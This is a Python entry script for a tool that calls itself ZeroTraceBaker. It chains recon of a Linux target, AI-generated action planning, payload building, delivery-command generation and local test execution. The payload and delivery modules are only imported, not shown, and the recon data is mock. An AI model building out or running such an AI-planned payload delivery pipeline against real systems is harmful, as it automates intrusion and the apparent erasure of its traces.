# cub: entry - clean_up_baker.py. Wires recon -> plan -> build -> deliver -> report
import time
import subprocess
from pathlib import Path
from cub.recon.runner import run_linux_recon
from cub.recon.parser import parse_recon_text
from cub.planner.plan import generate_plan_from_recon, write_dict
from cub.builder.cargo import build_payload
from cub.delivery.shell import generate_delivery_command
from cub.report.writer import write_report # <-- Import the writer

def main():
    print("[*] ZeroTraceBaker: Starting recon phase...")
    
    # 1. Recon
    raw_text = "Linux ubuntu-srv 5.15.0... (mock data)" 
    profile = parse_recon_text(raw_text)
    print(f"[+] Target Profile: {profile}")
    
    # 2. AI Planning
    print("[*] Starting AI planning phase...")
    try:
        plan = generate_plan_from_recon(raw_text)
    except Exception as e:
        print(f"[!] Planning failed: {e}")
        return
    
    print(f"[+] AI Actions selected: {plan.get('actions')}")
    
    # 3. Save Plan
    project_root = Path(__file__).resolve().parent.parent.parent
    local_plan_path = project_root / "plans" / "plan.json"
    write_dict(plan, local_plan_path)
    
    # 4. Build Payload
    binary_path = build_payload()
    
    # 5. Generate Delivery Command
    delivery_cmd = generate_delivery_command(binary_path, remote_plan_path="/tmp/plan.json")
    delivery_file = project_root / "plans" / "delivery_cmd.txt"
    with open(delivery_file, "w") as f:
        f.write(delivery_cmd)
        
    print(f"[+] Delivery command generated! Saved to: {delivery_file}")
    
    # 6. Execute & Time (Local testing)
    print("\n[*] Executing payload locally for testing...")
    
    start_time = time.perf_counter()
    
    # Run the binary and wait for it to finish
    result = subprocess.run([str(binary_path), str(local_plan_path)])
    
    end_time = time.perf_counter()
    duration_ms = int((end_time - start_time) * 1000)
    
    # 7. Generate Report
    report_path = project_root / "reports" / "report.json"
    write_report(
        profile=profile,
        plan=plan,
        exit_code=result.returncode,
        duration_ms=duration_ms,
        output_path=report_path
    )

if __name__ == "__main__":
    main()